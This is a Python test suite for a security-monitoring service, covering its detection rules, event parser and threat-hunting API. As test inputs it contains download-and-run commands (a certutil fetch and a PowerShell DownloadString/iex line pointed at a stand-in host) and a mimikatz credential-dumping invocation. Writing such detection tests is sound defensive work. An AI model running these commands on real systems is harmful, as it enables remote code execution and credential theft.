import json
import os
import sys
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path

os.environ["DATABASE_URL"] = "sqlite:///" + (Path(tempfile.mkdtemp()) / "test.db").as_posix()
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from fastapi.testclient import TestClient

import main
from collectors.collector import LiveActivityReader, parse_event_xml
from database.database import SessionLocal, engine, init_db
from detection_engine.engine import DetectionContext, decode_powershell, run_detection
from detection_engine.feeds import parse_feed, watch_list
from models.models import Base, Host, Log

START = datetime(2026, 5, 18, 12, 0, 0)
ENCODED = "powershell.exe -enc dwByAGkAdABlAC0AaABvAHMAdAAgAGgAaQA="


def event(event_id, seconds=0, **fields):
    return {"event_id": event_id, "source": "sysmon", "hostname": "PC1",
            "timestamp": (START + timedelta(seconds=seconds)).isoformat() + "Z", **fields}


def names(events):
    ctx = DetectionContext()
    return [alert["alert_type"] for item in events for alert in run_detection(item, ctx)]


class DetectionTests(unittest.TestCase):
    def test_brute_force_is_one_alert(self):
        self.assertEqual(names([event(4625, i) for i in range(10)]), ["Brute Force Login"])

    def test_slow_failures_do_not_alert(self):
        self.assertEqual(names([event(4625, i * 60) for i in range(10)]), [])

    def test_port_scan(self):
        scan = [event(3, i, src_ip="10.0.0.5", dst_ip="10.0.0.1", dst_port=i + 1) for i in range(20)]
        self.assertEqual(names(scan), ["Port Scan Detected"])

    def test_encoded_powershell_is_decoded(self):
        self.assertEqual(decode_powershell(ENCODED), "write-host hi")
        self.assertEqual(names([event(1, process="C:\\x\\powershell.exe", command_line=ENCODED)]),
                         ["Encoded PowerShell"])

    def test_execution_policy_is_not_encoded(self):
        command = "powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup-everything.ps1"
        self.assertEqual(names([event(1, process="powershell.exe", command_line=command)]), [])

    def test_opening_powershell_from_the_desktop_is_normal(self):
        opened = event(1, process="C:\\x\\powershell.exe", parent_process="C:\\Windows\\explorer.exe")
        self.assertEqual(names([opened]), [])

    def test_office_starting_a_shell(self):
        started = event(1, process="C:\\x\\cmd.exe", parent_process="C:\\o\\WINWORD.EXE")
        self.assertEqual(names([started]), ["Suspicious Parent-Child"])

    def test_lolbin_needs_risky_arguments(self):
        path = "C:\\Windows\\System32\\certutil.exe"
        self.assertEqual(names([event(1, process=path, command_line="certutil -hashfile a.txt")]), [])
        self.assertEqual(names([event(1, process=path, command_line="certutil -urlcache -f http://x/a.exe")]),
                         ["LOLBin Execution"])

    def test_score_never_exceeds_100(self):
        alert = run_detection(event(1, command_line="mimikatz.exe sekurlsa"), DetectionContext())[0]
        self.assertLessEqual(alert["score"], 100)
        self.assertEqual(alert["severity"], "CRITICAL")

    def test_log_cleared_and_service(self):
        self.assertEqual(names([event(1102) | {"source": "security"}]), ["Security Log Cleared"])
        self.assertEqual(names([event(7045, command_line="C:\\Windows\\Temp\\x.exe")]),
                         ["Suspicious Service Installed"])

    def test_many_sites_are_not_a_port_scan(self):
        browsing = [event(3, i, src_ip="10.0.0.5", dst_ip=f"1.1.1.{i}", dst_port=8000 + i) for i in range(20)]
        self.assertEqual(names(browsing), [])

    def test_connection_to_a_listed_network(self):
        watch_list.networks = {"Test list": parse_feed("; comment\n203.0.113.0/24 ; SBL1\n198.51.100.7\n")}
        self.addCleanup(watch_list.networks.clear)
        self.assertEqual(names([event(3, dst_ip="203.0.113.9", dst_port=443)]), ["Suspicious Network Connection"])
        self.assertEqual(names([event(3, dst_ip="192.0.2.1", dst_port=443)]), [])

    def test_powershell_scripts(self):
        self.assertEqual(names([event(4104, command_line="iex (New-Object Net.WebClient).DownloadString('http://x')")]),
                         ["Suspicious PowerShell Script"])
        self.assertEqual(names([event(4104, command_line="Get-ChildItem | Sort-Object Length")]), [])

    def test_defender_events(self):
        found = event(1116, threat="Trojan:Win32/Test") | {"source": "defender"}
        self.assertEqual(names([found, found]), ["Malware Detected"])
        self.assertEqual(names([event(5001) | {"source": "defender"}]), ["Defender Protection Disabled"])


class ParserTests(unittest.TestCase):
    def test_fields_are_read_by_name(self):
        xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
          <EventID>3</EventID><EventRecordID>42</EventRecordID><Computer>PC1</Computer>
          <TimeCreated SystemTime="2026-05-18T10:16:27.0221570Z"/></System><EventData>
          <Data Name="Image">C:\\a.exe</Data><Data Name="SourceIp">10.0.0.2</Data>
          <Data Name="DestinationIp">1.2.3.4</Data><Data Name="DestinationPort">443</Data></EventData></Event>"""
        parsed = parse_event_xml(xml, "sysmon")
        self.assertEqual((parsed["process"], parsed["dst_ip"], parsed["dst_port"], parsed["record_id"]),
                         ("C:\\a.exe", "1.2.3.4", 443, 42))
        self.assertEqual(main.parse_ts(parsed["timestamp"]).minute, 16)


class LiveTests(unittest.TestCase):
    def test_running_processes_are_reported_once(self):
        reader = LiveActivityReader()
        first = [e for e in reader.read() if e["event_id"] == 1]
        self.assertIn(os.getpid(), [json.loads(e["raw_json"])["pid"] for e in first])
        known = {e["record_id"] for e in first}
        again = [e for e in reader.read() if e["event_id"] == 1 and e["record_id"] in known]
        self.assertEqual(again, [])

    def test_restart_continues_after_the_bookmark(self):
        newest = max(e["record_id"] for e in LiveActivityReader().read() if e["event_id"] == 1)
        old = [e for e in LiveActivityReader(newest).read() if e["event_id"] == 1 and e["record_id"] <= newest]
        self.assertEqual(old, [])


class ApiTests(unittest.TestCase):
    @classmethod
    def tearDownClass(cls):
        engine.dispose()

    def setUp(self):
        Base.metadata.drop_all(engine)
        init_db()
        main.detection_ctx = DetectionContext()
        self.client = TestClient(main.app)
        main.ingest_event(event(1, process="C:\\x\\powershell.exe", command_line=ENCODED, user="john_doe"))

    def hunt(self, **body):
        response = self.client.post("/api/v1/hunt", json=body)
        self.assertEqual(response.status_code, 200, response.text)
        return response.json()

    def test_hunt_accepts_the_blank_form(self):
        result = self.hunt(query="", event_id="", username="", severity="", process="")
        self.assertEqual((result["total_logs"], result["total_alerts"]), (1, 1))

    def test_hunt_matches_words_separately(self):
        self.assertEqual(self.hunt(query="powershell -enc")["total_logs"], 1)
        self.assertEqual(self.hunt(query="powershell certutil")["total_logs"], 0)

    def test_hunt_treats_wildcards_literally(self):
        self.assertEqual(self.hunt(query="john_doe")["total_logs"], 1)
        self.assertEqual(self.hunt(query="%")["total_logs"], 0)

    def hits(self, query):
        result = self.hunt(query=query)
        return result["total_logs"], result["total_alerts"]

    def test_hunt_fields(self):
        main.ingest_event(event(3, process="C:\\x\\dotnet.exe", src_ip="10.0.0.5", dst_ip="10.0.0.1", dst_port=4444))
        for query, logs in {
            "process:powershell": 1, "process:shell.exe": 0, "process:*shell.exe": 1, "process:net.exe": 0,
            "process:dotnet.exe,cmd.exe": 1, "!process:powershell.exe": 1, "!parent:explorer.exe": 2,
            "port:4444,1337": 1, "!port:443,80 event:3": 1, "ip:10.0.0.1": 1, "ip:10.0.0.": 0, "ip:10.0.0.*": 1,
            "severity:high": 1, "!severity:high": 1, "mitre:T1059": 1, "C:\\x": 2, 'cmd:"-enc dwBy"': 1, '"': 2,
        }.items():
            self.assertEqual(self.hits(query)[0], logs, query)
        self.assertEqual(self.hits("event:1 severity:high"), (1, 1))
        self.assertEqual(self.hits("event:3")[1], 0)

    def test_hunt_explains_a_bad_number(self):
        response = self.client.post("/api/v1/hunt", json={"query": "port:https"})
        self.assertEqual(response.status_code, 422)
        self.assertIn("port: needs a number", response.json()["detail"])

    def test_hunt_histogram_counts_every_event_once(self):
        for i in range(10):
            main.ingest_event(event(3, i * 60, dst_ip="10.0.0.1", dst_port=443))
        for window in ({}, {"start_time": START.isoformat() + "Z", "end_time": (START + timedelta(minutes=9)).isoformat() + "Z"}):
            self.assertEqual(sum(b["count"] for b in self.hunt(query="event:3", **window)["histogram"]), 10)
        self.assertEqual(self.hunt(query="nothinghere")["histogram"], [])

    def test_groups_put_rare_values_first(self):
        for i in range(3):
            main.ingest_event(event(1, i, process="C:\\x\\git.exe", parent_process="C:\\x\\code.exe"))
        main.ingest_event(event(1, 9, process="C:\\x\\odd.exe", parent_process="C:\\x\\code.exe"))
        result = self.client.post("/api/v1/hunt/groups", json={"by": "parent_child"}).json()
        self.assertEqual([(g["values"][1], g["count"]) for g in result["groups"]],
                         [("C:\\x\\odd.exe", 1), ("C:\\x\\git.exe", 3)])
        self.assertEqual(self.client.post("/api/v1/hunt/groups", json={"by": "raw_json"}).status_code, 422)

    def test_event_detail_has_the_raw_event_and_its_alerts(self):
        log = self.client.get("/api/v1/logs").json()["logs"][0]
        detail = self.client.get(f"/api/v1/logs/{log['id']}").json()
        self.assertEqual([a["alert_type"] for a in detail["alerts"]], ["Encoded PowerShell"])
        self.assertEqual(self.client.get("/api/v1/logs/999").status_code, 404)

    def test_heartbeats_refresh_the_host_without_a_log(self):
        main.ingest_event({"source": "heartbeat", "hostname": "PC2", "host_ip": "10.0.0.9", "os": "Windows 11"})
        self.assertEqual(self.client.get("/api/v1/logs").json()["total"], 1)
        self.assertIn("PC2", [h["hostname"] for h in self.client.get("/api/v1/hosts").json()])

    def test_housekeeping_drops_old_logs_and_marks_hosts(self):
        with SessionLocal() as db:
            db.query(Log).update({"timestamp": main.utcnow() - timedelta(days=30)})
            db.query(Host).update({"last_seen": main.utcnow() - timedelta(hours=1)})
            db.commit()
        main.housekeeping()
        self.assertEqual(self.client.get("/api/v1/logs").json()["total"], 0)
        self.assertFalse(self.client.get("/api/v1/hosts").json()[0]["is_active"])

    def test_alert_can_be_acknowledged(self):
        alert = self.client.get("/api/v1/alerts").json()["alerts"][0]
        self.client.patch(f"/api/v1/alerts/{alert['id']}/acknowledge", json={"acknowledged": True})
        self.assertEqual(self.client.get("/api/v1/stats").json()["unacknowledged"], 0)
        self.assertEqual(self.client.get("/api/v1/alerts/999").status_code, 404)


if __name__ == "__main__":
    unittest.main()
